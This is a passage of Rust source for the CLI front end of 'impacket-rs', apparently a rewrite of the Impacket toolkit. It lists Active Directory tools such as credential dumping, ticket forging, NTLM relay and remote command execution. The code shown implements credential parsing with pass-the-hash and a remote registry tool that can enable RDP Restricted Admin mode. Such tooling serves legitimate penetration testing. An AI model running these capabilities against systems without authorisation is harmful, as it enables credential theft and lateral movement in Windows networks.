//! `impacket-rs`: Unified multi-call CLI for the Rust redesign of Impacket.
//!
//! Live protocol tools (require a reachable target):
//! - `DumpNTLMInfo` — SMB2/3 NTLMSSP host & domain discovery (TCP/445)
//! - `GetNPUsers`   — Kerberos AS-REP Roasting / pre-auth enumeration (TCP/88)
//! - `rpcdump`      — DCE/RPC Endpoint Mapper dump (TCP/135)
//! - `samrdump`     — MS-SAMR user enumeration over `\PIPE\samr` (ncacn_np)
//! - `lookupsid`    — MS-LSAT SID/RID resolution over `\PIPE\lsarpc` (ncacn_np)
//! - `netview`      — MS-SRVS `NetrShareEnum` share listing over `\PIPE\srvsvc` (ncacn_np)
//!
//! Local diagnostics: `compat-matrix`, `parse-target`, `ntlm-hash`, `krb5-asreq`, `smb-negotiate`,
//! `rpc-interfaces`, `bench-ndr`.

mod help;
mod completions;

use std::net::IpAddr;

use impacket_auth::{
    compute_ntlm_hashes_with_compat, compute_ntlmv1_response, compute_ntlmv2_response,
};
use impacket_core::{
    ad_ports, cldap_ping, encode_hex, hexdump, probe_targets, version, AdCompatProfile,
    CoreError, CredentialRecord, DiscoveredHost, FileTime, HostRecord, OperatorVault,
    ProberConfig, TargetList, TargetSpec,
};
use impacket_dcerpc::{
    get_arch_live, lookup_known_interface, rpcdump_live, EpmEndpointEntry, RpcBindPdu, RpcUuid,
    TcpRpcTransport, WELL_KNOWN_INTERFACES,
};
use impacket_auth::compute_ntlm_hashes;
use impacket_krb5::ccache::CCache;
use impacket_krb5::{
    change_password_kpasswd_live, extract_pac_from_ticket, extract_session_key_from_as_rep,
    get_np_users_live, get_tgs_live, get_tgt_live, parse_ticket_enc_part, send_as_req_kkdcp_live,
    send_as_req_live, send_fast_armored_as_req_live, string_to_key_aes128, string_to_key_aes256,
    FastArmorConfig, KdcAsResponse, KerberosEType, KpasswdResultCode, KrbErrorCode, Krb5AsReq,
    Krb5TgsReq, Pac, PacLogonInfo, PkinitCredentials, PkinitDhState, derive_pkinit_reply_key,
    TgtSession, CKSUMTYPE_CRC32, CKSUMTYPE_HMAC_MD5, CKSUMTYPE_HMAC_SHA1_96_AES128,
    CKSUMTYPE_HMAC_SHA1_96_AES256, CKSUMTYPE_RSA_MD5, DEFAULT_KKDCP_PATH, DEFAULT_KKDCP_PORT,
    PAC_PRIVSVR_CHECKSUM, PAC_SERVER_CHECKSUM,
};
use impacket_ldap::{
    filter_and, filter_equality, filter_or, filter_present, read_dacl, write_dacl, LdapClient,
    SearchScope,
};
use impacket_msrpc::{
    error_control_str, lsat::LsatClient,
    mgmt::{
        probe_opnums, MgmtClient, MGMT_INTERFACE_UUID, MGMT_VERSION_MAJOR, MGMT_VERSION_MINOR,
    },
    rrp::{
        encode_reg_data, format_reg_data, parse_reg_key_path, reg_type, RrpClient, KEY_READ,
        MAXIMUM_ALLOWED,
    },
    samr::SamrClient,
    samr_user_access,
    scmr::{access as scmr_access, service_state, service_type, start_type},
    srvs::SrvsClient,
    start_type_str, BkrpClient, GkdiClient, ScmrClient, SmbPipeTransport, TschClient, WkstClient,
    BKRP_INTERFACE_UUID, BKRP_VERSION_MAJOR, BKRP_VERSION_MINOR,
    GKDI_INTERFACE_UUID, GKDI_VERSION_MAJOR, GKDI_VERSION_MINOR,
};
use impacket_mssql::{MssqlClient, QueryResult};
use impacket_ndr::{
    ndr_struct, NdrDeserialize, NdrReader, NdrSerialize, NdrUnicodeString, NdrWriter, RpcSid,
};
use impacket_smb::{
    build_smb2_negotiate_request, build_smbv1_multiprotocol_negotiate, dump_ntlm_info_live,
    SmbCredential, SmbDialect, SmbServer, SmbServerConfig, SmbShare,
};
use std::env;
use std::time::{Duration, Instant};

ndr_struct! {
    pub struct BenchmarkSamrPacket {
        pub handle: [u8; 20],
        pub access_mask: u32,
        pub domain_name: NdrUnicodeString,
        pub domain_sid: RpcSid,
    }
}

const DEFAULT_TIMEOUT: Duration = Duration::from_secs(5);

// Well-known interface indices in WELL_KNOWN_INTERFACES.
const IFACE_SAMR: usize = 1;
const IFACE_LSAT: usize = 2;
const IFACE_SCMR: usize = 5;
const IFACE_SRVS: usize = 6;
const IFACE_RRP: usize = 7;
const IFACE_TSCH: usize = 8;
const IFACE_WKST: usize = 9;
const IFACE_RPRN: usize = 11;
const IFACE_EFSR: usize = 12;
const IFACE_DFSNM: usize = 13;
const IFACE_FSRVP: usize = 14;
const IFACE_ICPR: usize = 15;
const IFACE_EVEN6: usize = 17;

fn print_usage() {
    print!("{}", version::BANNER);
    println!();
    println!("LIVE PROTOCOL TOOLS (target = [[domain/]user[:password]@]<host>):");
    println!("  hosts [--pwned] [clear]                              Operator vault: list/manage discovered network hosts");
    println!("  creds [add|clear] [options]                          Operator vault: list/manage captured credentials");
    println!("  scan <TARGET> [-p PORTS] [-t THREADS]                NetExec-style multi-protocol port prober & OS fingerprinter");
    println!("  cldap <TARGET_DC> [--timeout MS]                     Unauthenticated CLDAP Netlogon ping topology extractor (UDP/389)");
    println!("  kerbrute -d <DOMAIN> --dc <IP> [options]             Kerberos AS-REQ pre-auth user enumerator & password sprayer");
    println!("  audit host <TARGET> [options]                        Agentless host security audit (LSA, CredGuard, WDigest, UAC, unquoted services)");
    println!("  audit domain <TARGET> [options]                      Agentless AD domain audit (Kerberoasting, AS-REP, AdminCount, delegations)");
    println!("  reg <TARGET> <action> [options]                      Windows Remote Registry CLI (query/add/delete/save over MS-RRP)");
    println!("  services <TARGET> <action> [options]                 Windows Remote Services management (MS-SCMR over \\PIPE\\svcctl)");
    println!("  eventlog <TARGET> [-channel <C>] [-xpath <Q>] [opt]  Windows Event Log query & live stream ([MS-EVEN6] over \\PIPE\\eventlog)");
    println!("  mssqlclient <TARGET> [-windows-auth|-sql-auth] [opt] Microsoft SQL Server client & interactive shell (TCP/1433)");
    println!("  DumpNTLMInfo <TARGET> [-port 445]                    Credential-less SMB2/3 NTLMSSP host & domain dumper");
    println!("  GetNPUsers <DOMAIN/USER@KDC_IP>                      Kerberos AS-REP Roasting & pre-auth scanner (TCP/88)
  GetUserSPNs <TARGET> [-request] [-user <name>]       Active Directory SPN discovery & Kerberoast ticket collector (LDAP + TCP/88)");
    println!("  GetUserPAC <TARGET|TICKET> [-target-user <U>] [opt]  Extract & inspect Kerberos PAC from KDC or ticket file");
    println!("  GetADUsers <TARGET> [-all] [-user <username>]        Active Directory user & mailbox enumerator (LDAP TCP/389)");
    println!("  GetADComputers <TARGET> [-computer <name>]           Active Directory computer accounts enumerator (LDAP TCP/389)");
    println!("  bloodhound <TARGET> [-o <OUT>] [-zip|-json]          BloodHound CE (v5+) Active Directory collector & ingestor");
    println!("  GetLAPSPassword <TARGET> [-computer <name>]          Query Active Directory LAPS / Windows LAPS passwords (LDAP TCP/389)");
    println!("  CheckLDAPStatus <TARGET> [-port <port>]              Audit LDAP RootDSE, supported capabilities & signing enforcement");
    println!("  addcomputer <TARGET> [-computer-name <N>] [options]  Provision a computer account in Active Directory (LDAP TCP/389)");
    println!("  badsuccessor <TARGET> [-action <search|add|del|mod>] Windows Server 2025 dMSA exploitation suite (BadSuccessor)");
    println!("  dacledit <TARGET> -target-dn <DN> [options]          Inspect or modify Active Directory DACL permissions (LDAP TCP/389)");
    println!("  owneredit <TARGET> -dn <DN> [-action query|set]      Query or change Active Directory object owner SID (LDAP TCP/389)");
    println!("  dnstool <TARGET> -action <query|add|del> [options]   Active Directory Integrated DNS record management ([MS-DNSP] LDAP)");
    println!("  certipy <action> <TARGET> [options]                  Active Directory Certificate Services ([MS-ICPR] \\PIPE\\cert & ESC1-ESC15)");
    println!("  whisker <action> <TARGET> [options]                  Active Directory Shadow Credentials ([MS-ADTS] msDS-KeyCredentialLink)");
    println!("  coerce <TARGET> -listener <L> [-method <M>] [options] Active Directory auth coercion ([MS-EFSR], [MS-RPRN], [MS-FSRVP], [MS-DFSNM])");
    println!("  dfsclient <TARGET> [-enum|-info <P>|-add|-remove]    Active Directory DFS Namespace management ([MS-DFSNM] \\PIPE\\netdfs)");
    println!("  ldapsearch <TARGET> [-base <dn>] [-filter <f>]       Active Directory generic LDAP directory search (TCP/389)");
    println!("  ldapclient <TARGET> [options]                        Interactive Active Directory administrative shell & REPL (TCP/389)");
    println!("  getTGT <DOMAIN/USER[:PASS]@KDC_IP> [-hashes :NT]     Request a TGT via RC4 PA-ENC-TIMESTAMP pre-auth");
    println!("  getST <TARGET> -spn <SPN> [-impersonate <USER>]      Request Service Ticket via TGS-REQ or S4U (S4U2Self/Proxy)");
    println!("  getArch <TARGET> [port]                              Remote OS architecture detection (32-bit vs 64-bit via NDR64 bind)");
    println!("  machine_role <TARGET> [-hashes LM:NT]                Query workstation/server domain-join role & OS version (MS-WKST)");
    println!("  rpcdump <TARGET> [-port 135]                         DCE/RPC Endpoint Mapper service dumper (TCP/135)");
    println!("  rpcmap <TARGET> [-port 135] [-pipe <PIPE>] [options] DCE/RPC interface scanner & opnum prober (TCP/SMB)");
    println!("  oxidquery <TARGET> [-port 135]                       DCOM IObjectExporter interface & binding resolver (TCP/135)");
    println!("  samrdump <TARGET> [-hashes LM:NT] [--compat ...]     MS-SAMR (\\PIPE\\samr) user & domain enumerator");
    println!("  samedit -sam <SAM> -system <SYS> -user <U> -pass <P> Modify local user passwords in offline SAM/SYSTEM hives");
    println!("  changepasswd <TARGET> -new-pass <NEW> [options]      Change or reset password via SAMR or Kerberos (TCP/445 or 464)");
    println!("  Get-GPPPassword <TARGET> [-xmlfile <FILE>] [-share SYSVOL] Extract & decrypt Group Policy Preferences cpassword (SYSVOL or offline XML)");
    println!("  lookupsid <TARGET> [-hashes LM:NT] [-rights] [maxRid] MS-LSAT (\\PIPE\\lsarpc) SID/RID resolver & rights enumerator");
    println!("  netview <TARGET> [-hashes LM:NT] [-users] [-info] [-sessions] [-files] MS-SRVS (\\PIPE\\srvsvc) shares/sessions/files & MS-WKST (\\PIPE\\wkssvc) users");
    println!("  netfiles <TARGET> [-hashes LM:NT]                    MS-SRVS (\\PIPE\\srvsvc) opened files & file locks enumerator");
    println!("  net <action> <TARGET> [options]                      Remote net.exe CLI: user, group, localgroup, share, session (SAMR / SRVS)");
    println!("  wmiquery <TARGET> -query <WQL> [options]             WMI / WQL query client & object schema inspector");
    println!("  wmipersist <TARGET> [-action list|info|remove] [opt] WMI Event Subscription & Persistence Manager ([wmipersist.py])");
    println!("  wspsearch <TARGET> -query <Q> [options]              Windows Search Protocol client & remote catalog query ([MS-WSP])");
    println!("  rdp_check <HOST> [-port 3389]                        Audit RDP connection, TLS support & CredSSP / NLA enforcement");
    println!("  registry-read -hive <FILE> | <TARGET> -key <K> [opt] Read offline registry hives or remote registry keys via MS-RRP");
    println!("  tstool <TARGET> [-action list|info|xml|delete|run]   Windows Terminal Services & Task Scheduler inspection ([MS-TSCH])");
    println!("  ping <HOST> [-port <P>] [-count <N>] [-timeout <MS>] Measure TCP connection reachability & latency statistics");
    println!("  tracer <TARGET> [-port <PORT>] [-max-hops <N>]       TCP traceroute & network hop prober ([tracer.py])");
    println!("  sniffer [-pcap <FILE>] [-filter <PORT>] [-test]      Network packet sniffer & protocol dissector ([sniffer.py])");
    println!("  mqtt_check <HOST> [-port 1883] [-user <U>] [-pass <P>] Audit MQTT broker connection & anonymous access ([MQTT-3.1.1])");
    println!("  klist [TICKET_FILE]                                  Inspect cached Kerberos tickets, encryption types & PACs (.ccache / .kirbi)");
    println!("  attrib <TARGET> <SHARE> <PATH> [+/-R] [+/-H]...      Query & modify remote SMB file attributes (READONLY/HIDDEN/SYSTEM)");
    println!("  filetime <VAL> | <TARGET> <SHARE> <PATH> [-set <T>]  Convert FileTime <-> ISO 8601 or touch remote SMB file timestamps");
    println!("  mssqlinstance <TARGET> [-port 1434]                  Discover MSSQL instances & ports over UDP ([MC-SQLR])");
    println!("  checkMSSQLStatus <TARGET> [-port 1433]               Audit MSSQL TDS version, TLS encryption mode & channel binding");
    println!("  smbclient <TARGET> [-batch <F>|-c <cmds>] [options]  Interactive SMB shell or batch script automation");
    println!("  smbserver <SHARE> <PATH> [options]                   Pure-Rust SMB2/3 file server & NetNTLMv2 hash capture");
    println!("  psexec <TARGET> \"<command>\" [-share ADMIN$]           PSEXEC Service exec; output via SMB file");
    println!("  smbexec <TARGET> \"<command>\" [-hashes LM:NT]         MS-SCMR service exec; output via C$ file");
    println!("  atexec <TARGET> \"<command>\" [-hashes LM:NT]          MS-TSCH scheduled-task exec; output via C$ file");
    println!("  atq <TARGET> [-path <DIR>] [-info <TASK>] [-xml <TASK>] MS-TSCH (\\PIPE\\atsvc) scheduled task enumerator & inspector");
    println!("  wmiexec <TARGET> \"<command>\" [-share ADMIN$]          WMI Win32_Process exec; output via SMB file");
    println!("  dcomexec <TARGET> \"<command>\" [-object <name>]        DCOM automation exec (MMC20/ShellWindows/ShellBrowserWindow)");
    println!("  secretsdump <TARGET> [-hashes LM:NT] [-just-dc] [-just-dc-user <user>] [-security] [-use-vss] [-use-reg] Dump SAM/LSA via RRP/VSS or AD credentials via DRSUAPI DCSync");
    println!("  secretsdump-local <SAM_FILE> <SYSTEM_FILE> [SEC_FILE] Dump local SAM hashes and LSA secrets/cached logons");
    println!("  regsecrets <TARGET> [-hashes LM:NT] [-security]      Dump SAM/LSA secrets in-memory via RRP (zero disk writes)");
    println!("  ntdsdump <SYSTEM_FILE> <NTDS_FILE>                   Offline Active Directory domain NT/LM hashes dumper");
    println!("  esentutl <DATABASE_FILE> [tables|table <NAME>]        Extensible Storage Engine (ESE) offline database inspector");
    println!("  dpapi <masterkey|blob|credential> <FILE> [-key <HEX>] Windows DPAPI MasterKey, Blob & Credential offline decryptor");
    println!("  dpapidump <TARGET> [options]                          Remote DPAPI SYSTEM credentials and MasterKeys harvester");
    println!("  keylistattack [TARGET] -rodcNo <NO> -rodcKey <HEX>   Dump domain user secrets via MS-KILE KERB-KEY-LIST attack (RODC)");
    println!("  ticketConverter <INPUT> <OUTPUT> [-b]                Convert between .kirbi (Mimikatz) and .ccache (MIT)");
    println!("  ticketer -domain-sid <SID> -domain <D> [options]     Forge Kerberos Golden and Silver Tickets (.ccache / .kirbi)");
    println!("  describeTicket <TICKET_FILE>                         Inspect Kerberos .ccache or .kirbi ticket structures");
    println!("  rbcd <TARGET> -delegate-to <TARGET_DN> [options]     Configure or inspect Resource-Based Constrained Delegation (RBCD)");
    println!("  findDelegation <TARGET> [-base <DN>] [-graph] [-json] Scan Active Directory for Unconstrained, Constrained, and RBCD");
    println!("  trueTree <TARGET> [-base <DN>]                       Discover Active Directory domain trust relationships & forest hierarchy");
    println!("  raiseChild <CHILD_DC> [options] <OUT_TICKET>         Child domain to forest root elevation via Golden Ticket + ExtraSids");
    println!("  smbpasswd <TARGET> -new-pass <PASS> [options]        Change user password via MS-SAMR over SMB");
    println!("  split <FILE> [-size <BYTES>]                         Split database or memory dump files into chunks");
    println!("  ntlmrelayx -t <TARGET>|-tf <FILE> [-proto http|smb]  NTLM cross-protocol relay engine (HTTP/SMB/LDAP/MSSQL)");
    println!();
    println!("LOCAL DIAGNOSTIC SUBCOMMANDS:");
    println!("  compat-matrix                                        Show Active Directory compatibility profiles (Windows 2000 - Server 2025)");
    println!("  parse-target <TARGET> [-hashes LM:NT]                Parse Impacket [[domain/]user[:pass]@]<host> spec");
    println!("  ntlm-hash <PASSWORD> [--legacy-lm]                   Compute LM/NT hashes, NTLMv1/ESS & NTLMv2 responses");
    println!("  krb5-asreq <REALM> <USER> [legacy|auto|modern]       Build RFC 4120 Kerberos AS-REQ PDU");
    println!("  smb-negotiate [legacy|auto|modern]                   Build SMBv1/SMB2/SMB3.1.1 Negotiate PDUs");
    println!("  rpc-interfaces                                       Inspect MSRPC interface catalog & SAMR Bind PDU");
    println!("  bench-ndr [ITERATIONS]                               Benchmark compile-time NDR marshaling throughput");
    println!("  completions <bash|zsh|fish|powershell>               Generate shell auto-completion scripts");
    println!();
    println!("GLOBAL OPTIONS (applicable across all network tools):");
    println!("  -proxy <URL>, --proxy <URL>   Route traffic through SOCKS5 (socks5://host:port) or HTTP (http://host:port) proxy");
    println!("                                (auto-detected from ALL_PROXY, HTTPS_PROXY, HTTP_PROXY environment variables)");
    println!("  --compat <PROFILE>            Active Directory dialect: legacy (Win2000), auto (universal), modern (Win2025)");
}

fn parse_compat_flag(args: &[String]) -> AdCompatProfile {
    for i in 0..args.len() {
        if (args[i] == "--compat" || args[i] == "-compat") && i + 1 < args.len() {
            if let Ok(p) = AdCompatProfile::parse(&args[i + 1]) {
                return p;
            }
        }
    }
    AdCompatProfile::UniversalAuto
}

/// Parses `arg0` as a target spec, applying optional universal credential & connection flags:
/// `-hashes <LM:NT>`, `-p` / `-password <PASS>`, `-k` / `-use-kerberos`, `-no-pass`, `-aesKey <HEX>`,
/// `-dc-ip <IP>`, `-target-ip <IP>`, `-proxy <URL>`.
fn parse_target_with_hashes(args: &[String]) -> Result<TargetSpec, String> {
    if args.is_empty() {
        return Err("missing TARGET ([[domain/]user[:password]@]<host>)".into());
    }
    let mut spec = TargetSpec::parse(&args[0]).map_err(|e| e.to_string())?;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-hashes" if i + 1 < args.len() => {
                spec = spec.with_hashes(&args[i + 1]).map_err(|e| e.to_string())?;
                i += 1;
            }
            "-p" | "-password" if i + 1 < args.len() => {
                spec = spec.with_password(&args[i + 1]);
                i += 1;
            }
            "-k" | "-use-kerberos" => {
                spec = spec.with_kerberos(true);
            }
            "-no-pass" => {
                spec = spec.with_no_pass(true);
            }
            "-aesKey" if i + 1 < args.len() => {
                spec = spec.with_aes_key(&args[i + 1]).map_err(|e| e.to_string())?;
                i += 1;
            }
            "-dc-ip" if i + 1 < args.len() => {
                spec = spec.with_dc_ip(&args[i + 1]);
                i += 1;
            }
            "-target-ip" if i + 1 < args.len() => {
                spec = spec.with_target_ip(&args[i + 1]);
                i += 1;
            }
            "-proxy" | "--proxy" if i + 1 < args.len() => {
                spec = spec.with_proxy_url(&args[i + 1]).map_err(|e| e.to_string())?;
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }
    spec = spec.with_compat_profile(parse_compat_flag(args));
    Ok(spec)
}

/// Builds the SMB credential (pass-the-hash or password) from a parsed target spec.
fn credential_from(spec: &TargetSpec) -> Result<SmbCredential, String> {
    if let Some(h) = &spec.hashes {
        Ok(SmbCredential::NtlmHashes(h.clone()))
    } else if let Some(p) = &spec.password {
        Ok(SmbCredential::Password(p.expose_secret().to_string()))
    } else if spec.no_pass || (spec.username.is_empty() && spec.domain.is_empty()) {
        Ok(SmbCredential::Password(String::new()))
    } else {
        Err("authentication required: provide a password (user:pass@host), -hashes LM:NT, or -no-pass".into())
    }
}

/// Opens an authenticated `ncacn_np` transport to the given pipe + interface.
/// If `pipe` is empty or `"auto"`, resolves the named pipe dynamically via EPM (TCP/135).
fn open_pipe_transport(
    spec: &TargetSpec,
    pipe: &str,
    iface_idx: usize,
) -> Result<SmbPipeTransport, CoreError> {
    let cred = credential_from(spec).map_err(CoreError::ProtocolError)?;
    let iface = &WELL_KNOWN_INTERFACES[iface_idx];
    let host = spec.effective_target_ip();

    let effective_pipe = if pipe.is_empty() || pipe.eq_ignore_ascii_case("auto") {
        let resolved = impacket_dcerpc::resolve_named_pipe(
            host,
            &iface.uuid,
            iface.version_major,
            DEFAULT_TIMEOUT,
        )?;
        resolved
            .trim_start_matches(r"\PIPE\")
            .trim_start_matches(r"\pipe\")
            .trim_start_matches('\\')
            .trim_start_matches('/')
            .to_string()
    } else {
        pipe.trim_start_matches(r"\PIPE\")
            .trim_start_matches(r"\pipe\")
            .trim_start_matches('\\')
            .trim_start_matches('/')
            .to_string()
    };

    SmbPipeTransport::connect(
        host,
        &spec.domain,
        &spec.username,
        &cred,
        &effective_pipe,
        iface.uuid,
        iface.version_major,
        iface.version_minor,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    )
}

/// Enumerates domains over SAMR and returns `(domain_name, domain_sid)` for the first account domain
/// (the first domain whose name is not `Builtin`).
fn samr_account_domain(spec: &TargetSpec) -> Result<(String, RpcSid), CoreError> {
    let transport = open_pipe_transport(spec, "samr", IFACE_SAMR)?;
    let mut client = SamrClient::new(transport);
    let server_name = format!(r"\\{}", spec.effective_target_ip());
    let server_handle = client.connect5(&server_name, 0x0000_0230)?;
    let domains = client.enumerate_domains(&server_handle)?;
    let name = domains
        .into_iter()
        .map(|d| d.name)
        .find(|n| !n.eq_ignore_ascii_case("Builtin"))
        .ok_or_else(|| CoreError::ProtocolError("no account domain returned by SAMR".into()))?;
    let sid = client.lookup_domain(&server_handle, &name)?;
    Ok((name, sid))
}

fn cmd_reg(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: reg <TARGET> <action> [options]");
        println!("Actions:");
        println!("  query  -keyName <KEY> [-valueName <VAL>]");
        println!("  dump   -keyName <KEY>                       Dump registry subtree & all values recursively");
        println!("  export -keyName <KEY> [-file <LOCAL_FILE>]  Export registry subtree to Windows .reg format");
        println!("  add    -keyName <KEY> [-valueName <VAL>] [-type <TYPE>] [-data <DATA>]");
        println!("  delete -keyName <KEY> [-valueName <VAL>]");
        println!("  save   -keyName <KEY> -file <REMOTE_FILE>");
        println!("  restricted-admin [enable|disable]           Query or toggle RDP Restricted Admin Mode");
        println!();
        println!("Options:");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        println!("  -keyName, -key     Registry key path (e.g. HKLM\\Software\\Microsoft)");
        println!("  -valueName, -value Registry value name (omit in query to enumerate all)");
        println!("  -type              Value type (REG_SZ, REG_DWORD, REG_BINARY, REG_MULTI_SZ, etc.)");
        println!("  -data              Value data to set");
        println!("  -file              Destination path (remote file for save, local for export)");
        return;
    }
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };

    let mut action = "query";
    let mut key_name: Option<String> = None;
    let mut value_name: Option<String> = None;
    let mut reg_type_str = "REG_SZ";
    let mut data_str: Option<String> = None;
    let mut file_path: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "query" | "add" | "delete" | "save" | "dump" | "export" | "restricted-admin" | "rdp-admin" => {
                action = match args[i].as_str() {
                    "query" => "query",
                    "add" => "add",
                    "delete" => "delete",
                    "save" => "save",
                    "dump" => "dump",
                    "export" => "export",
                    "restricted-admin" | "rdp-admin" => {
                        if i + 1 < args.len() && !args[i + 1].starts_with('-') {
                            data_str = Some(args[i + 1].clone());
                            i += 1;
                        }
                        "restricted-admin"
                    }
                    _ => unreachable!(),
                };
            }
            "-key" | "-keyName" => {
                if i + 1 < args.len() {
                    key_name = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-value" | "-valueName" => {
                if i + 1 < args.len() {
                    value_name = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-type" => {
                if i + 1 < args.len() {
                    reg_type_str = &args[i + 1];
                    i += 1;
                }
            }
            "-data" => {
                if i + 1 < args.len() {
                    data_str = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-file" => {
                if i + 1 < args.len() {
                    file_path = Some(args[i + 1].clone());
                    i += 1;
                }
            }
            "-hashes" | "-compat" | "--compat" => {
                i += 1;
            }
            _ => {}
        }
        i += 1;
    }

    if action == "restricted-admin" {
        let result = (|| -> Result<(), CoreError> {
            let transport = open_pipe_transport(&spec, "winreg", IFACE_RRP)?;
            let mut client = RrpClient::new(transport);
            if let Some(subcmd) = &data_str {
                match subcmd.to_ascii_lowercase().as_str() {
                    "enable" | "1" | "on" | "true" => {
                        client.set_rdp_restricted_admin(true)?;
                        println!("[+] Successfully ENABLED RDP Restricted Admin Mode (DisableRestrictedAdmin=0).");
                        println!("[+] Pass-the-Hash / NTLM Network Logon over RDP is now PERMITTED.");
                    }
                    "disable" | "0" | "off" | "false" => {
                        client.set_rdp_restricted_admin(false)?;
                        println!("[+] Successfully DISABLED RDP Restricted Admin Mode (DisableRestrictedAdmin=1).");
                    }
                    other => {
                        eprintln!("[-] Unknown setting '{}': use 'enable' or 'disable'", other);
                    }
                }
            } else {
                let enabled = client.query_rdp_restricted_admin()?;
                if enabled {
                    println!("[+] RDP Restricted Admin Mode: ENABLED (DisableRestrictedAdmin=0)");
                    println!("[+] Pass-the-Hash / NTLM Network Logon over RDP is PERMITTED.");
                } else {
                    println!("[-] RDP Restricted Admin Mode: DISABLED (or not configured)");
                    println!("[-] Pass-the-Hash over RDP is NOT permitted without credentials.");
                }
            }
            Ok(())
        })();
        if let Err(e) = result {
            eprintln!("[-] Error: {}", e);
            std::process::exit(1);
        }
        return;
    }

    let key_str = match key_name {
        Some(k) => k,
        None => {
            eprintln!("[-] Missing mandatory registry key path (-keyName <KEY>)");
            std::process::exit(1);
        }
    };

    let result = (|| -> Result<(), CoreError> {
        let (hive, subkey) = parse_reg_key_path(&key_str)?;
        let transport = open_pipe_transport(&spec, "winreg", IFACE_RRP)?;
        let mut client = RrpClient::new(transport);

        let root_handle = client.open_hive(hive, MAXIMUM_ALLOWED)?;

        match action {
            "query" => {
                let target_handle = if subkey.is_empty() {
                    root_handle
                } else {
                    client.open_key(&root_handle, &subkey, KEY_READ | MAXIMUM_ALLOWED)?
                };

                if let Some(vname) = &value_name {
                    let (vtype, vdata) = client.query_value(&target_handle, vname)?;
                    println!("    {}    {}    {}", vname, reg_type::name(vtype), format_reg_data(vtype, &vdata));
                } else {
                    println!("{}\\{}", hive.name(), subkey);
                    let mut v_idx = 0;
                    while let Ok(Some((vname, vtype, vdata))) = client.enum_value(&target_handle, v_idx) {
                        let display_name = if vname.is_empty() { "(Default)".to_string() } else { vname };
                        println!("    {}    {}    {}", display_name, reg_type::name(vtype), format_reg_data(vtype, &vdata));
                        v_idx += 1;
                    }
                    let mut k_idx = 0;
                    while let Ok(Some(kname)) = client.enum_key(&target_handle, k_idx) {
                        if subkey.is_empty() {
                            println!("{}\\{}", hive.name(), kname);
                        } else {
                            println!("{}\\{}\\{}", hive.name(), subkey, kname);
                        }
                        k_idx += 1;
                    }
                }

                if !subkey.is_empty() {
                    let _ = client.close_key(&target_handle);
                }
            }
            "add" => {
                if subkey.is_empty() {
                    return Err(CoreError::ProtocolError("Cannot create or modify root hive directly".into()));
                }
                let key_handle = client.create_key(&root_handle, &subkey, MAXIMUM_ALLOWED)?;
                if let Some(vname) = &value_name {
                    let dstr = data_str.unwrap_or_default();
                    let dw_type = reg_type::parse(reg_type_str).ok_or_else(|| {
                        CoreError::ProtocolError(format!("Unknown registry type '{}'", reg_type_str))
                    })?;
                    let bytes = encode_reg_data(dw_type, &dstr)?;
                    client.set_value(&key_handle, vname, dw_type, &bytes)?;
                    println!("[+] Set value '{}\\{}' ({}) to '{}'", subkey, vname, reg_type::name(dw_type), dstr);
                } else {
                    println!("[+] Created key '{}\\{}'", hive.name(), subkey);
                }
                let _ = client.close_key(&key_handle);
            }
            "delete" => {
                if let Some(vname) = &value_name {
                    let key_handle = client.open_key(&root_handle, &subkey, MAXIMUM_ALLOWED)?;
                    client.delete_value(&key_handle, vname)?;
                    println!("[+] Deleted value '{}\\{}'", subkey, vname);
                    let _ = client.close_key(&key_handle);
                } else {
                    client.delete_key(&root_handle, &subkey)?;
                    println!("[+] Deleted key '{}\\{}'", hive.name(), subkey);
                }
            }
            "save" => {
                let dest = file_path.ok_or_else(|| {
                    CoreError::ProtocolError("Missing remote destination file path (-file <PATH>)".into())
                })?;
                let key_handle = if subkey.is_empty() {
                    root_handle
                } else {
                    client.open_key(&root_handle, &subkey, MAXIMUM_ALLOWED)?
                };
                client.save_key(&key_handle, &dest)?;
                println!("[+] Saved hive '{}\\{}' to remote file '{}'", hive.name(), subkey, dest);
                if !subkey.is_empty() {
                    let _ = client.close_key(&key_handle);
                }
            }
            "dump" => {
                let target_handle = if subkey.is_empty() {
                    root_handle
                } else {
                    client.open_key(&root_handle, &subkey, KEY_READ | MAXIMUM_ALLOWED)?
                };
                println!("[*] Dumping registry tree under '{}\\{}'...", hive.name(), subkey);
                let values = client.enum_all_values(&target_handle)?;
                for (vname, vtype, vdata) in values {
                    let display_name = if vname.is_empty() { "(Default)".to_string() } else { vname };
                    println!("    {}    {}    {}", display_name, reg_type::name(vtype), format_reg_data(vtype, &vdata));
                }
                let subkeys = client.enum_all_subkeys(&target_handle)?;
                for kname in subkeys {
                    let child_path = if subkey.is_empty() { kname } else { format!("{}\\{}", subkey, kname) };
                    println!("\n{}\\{}", hive.name(), child_path);
                    if let Ok(child_handle) = client.open_key(&root_handle, &child_path, KEY_READ | MAXIMUM_ALLOWED) {
                        if let Ok(cvals) = client.enum_all_values(&child_handle) {
                            for (vname, vtype, vdata) in cvals {
                                let display_name = if vname.is_empty() { "(Default)".to_string() } else { vname };
                                println!("    {}    {}    {}", display_name, reg_type::name(vtype), format_reg_data(vtype, &vdata));
                            }
                        }
                        let _ = client.close_key(&child_handle);
                    }
                }
                if !subkey.is_empty() {
                    let _ = client.close_key(&target_handle);
                }
            }
            "export" => {
                let target_handle = if subkey.is_empty() {
                    root_handle
                } else {
                    client.open_key(&root_handle, &subkey, KEY_READ | MAXIMUM_ALLOWED)?
                };
                let mut reg_content = String::from("Windows Registry Editor Version 5.00\n\n");
                let full_key_name = format!("[{}\\{}]", hive.name(), subkey);
                reg_content.push_str(&full_key_name);
                reg_content.push('\n');

                let values = client.enum_all_values(&target_handle)?;
                for (vname, vtype, vdata) in values {
                    let entry = match vtype {
                        1 | 2 => {
                            let text = format_reg_data(vtype, &vdata);
                            if vname.is_empty() {
                                format!("@=\"{}\"\n", text.replace('\\', "\\\\").replace('"', "\\\""))
                            } else {
